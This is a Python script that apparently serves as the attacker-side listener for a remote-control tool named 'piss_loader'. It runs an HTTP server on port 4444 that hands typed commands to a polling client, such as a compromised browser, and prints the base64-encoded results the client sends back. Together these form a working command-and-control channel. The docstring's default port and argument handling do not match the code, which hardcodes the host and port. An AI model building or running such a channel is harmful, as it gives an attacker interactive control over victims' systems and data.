#!/usr/bin/env python3
"""
piss_loader bridge - interactive shell over http

flow:
    GET  /            -> block in the terminal waiting for input, then
                         respond with {"d": "<input>"}
    POST /            -> read the body, print it in the terminal
                         response is just an ack

run: python3 bridge.py [port]   (default 8765)
"""

import base64
import http.server
import json
import threading

HOST = "192.168.0.4"
PORT = 4444


class BridgeHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def send_json(self, body):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass  # client went away mid-response; nothing to do

    def do_GET(self):
        try:
            line = input("piss> ")
        except EOFError:
            line = ""
        self.send_json(json.dumps({"d": line}, separators=(",", ":")).encode())

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)
        try:
            payload = json.loads(raw or b"{}")
        except ValueError:
            payload = {"d": raw.decode("utf-8", "replace")}
        data = payload.get("d", "")
        try:
            data = base64.b64decode(data).decode("utf-8", "replace")
        except Exception:
            pass  # not b64 -> print as-is
        print(data)
        self.send_json(json.dumps({"ok": True}, separators=(",", ":")).encode())

    def log_message(self, fmt, *args):
        pass  # keep the terminal clean


def main():
    # input() happens in the handler; use a lock so only one prompt at a time
    prompt_lock = threading.Lock()

    class LockedHandler(BridgeHandler):
        def do_GET(self):
            with prompt_lock:
                BridgeHandler.do_GET(self)

    http.server.ThreadingHTTPServer.allow_reuse_address = True
    server = http.server.ThreadingHTTPServer((HOST, PORT), LockedHandler)
    print(f"[bridge] listening on http://{HOST}:{PORT}")
    print("[bridge] GET / -> you type, browser receives {\"d\": ...}")
    print("[bridge] POST / -> browser sends, printed here")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[bridge] bye")


if __name__ == "__main__":
    main()
